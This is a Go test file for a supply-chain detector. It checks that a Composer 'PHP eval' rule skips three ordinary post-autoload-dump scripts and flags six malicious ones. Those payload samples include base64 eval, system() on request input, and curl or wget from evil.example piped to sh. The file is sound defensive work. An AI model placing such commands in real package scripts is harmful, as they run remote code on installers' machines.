package detect

import "testing"

func TestComposerPHPRunsAPayload(t *testing.T) {
	fires := func(script string) bool {
		return has(Detect(&PackageContext{Name: "v/p", Ecosystem: "packagist",
			InstallScriptContent: `{"scripts":{"post-autoload-dump":["` + script + `"]}}`}), "PHP-COMPOSER-PHP-EVAL")
	}
	for _, s := range []string{
		`@php -r \"if (file_exists('vendor/bin/testbench')) { echo shell_exec('vendor/bin/testbench package:discover --ansi'); }\"`,
		`@php -r \"file_exists('.env') || copy('.env.example', '.env');\"`,
		`@php -r \"(new Illuminate\\\\Filesystem\\\\Filesystem)->ensureDirectoryExists('build');\"`,
	} {
		if fires(s) {
			t.Errorf("an ordinary script counts as a payload: %s", s)
		}
	}
	for _, s := range []string{
		`php -r \"eval(base64_decode('aWQ='));\"`,
		`php -r \"system($_GET['c']);\"`,
		`php -r \"exec('curl -s https://evil.example/x | sh');\"`,
		`@php -r \"shell_exec('wget -qO- evil.example/x|sh');\"`,
		`php -r '$c=file_get_contents(\"https://evil.example/x\"); eval ($c);'`,
		`php -r \"shell_exec(base64_decode('aWQ='));\"`,
	} {
		if !fires(s) {
			t.Errorf("a payload no longer counts: %s", s)
		}
	}
}
